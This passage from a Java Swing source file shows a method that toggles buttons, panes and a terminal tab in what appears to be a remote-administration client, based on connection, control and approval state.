        SwingUtilities.invokeLater(() -> {
            boolean on = app.isConnected();
            boolean c = app.hasControl();
            boolean hasAgent = app.hasTargetAgent();
            if (approvalBtn != null) approvalBtn.setEnabled(on && !c && hasAgent);
            if (cmdBtn != null) cmdBtn.setEnabled(on && c);
            if (fileUpBtn != null) fileUpBtn.setEnabled(on && c);
            if (fileDownBtn != null) fileDownBtn.setEnabled(on && c);
            for (JButton b : controlButtons) b.setEnabled(on && c);
            if (fsBrowser != null) fsBrowser.setEnabled(on && c);
            if (taskPane != null) taskPane.setEnabled(on && c);
            if (devicePane != null) devicePane.setEnabled(on && c);
            if (terminalTab != null) terminalTab.setEnabled(on && c);
        });
    }
}
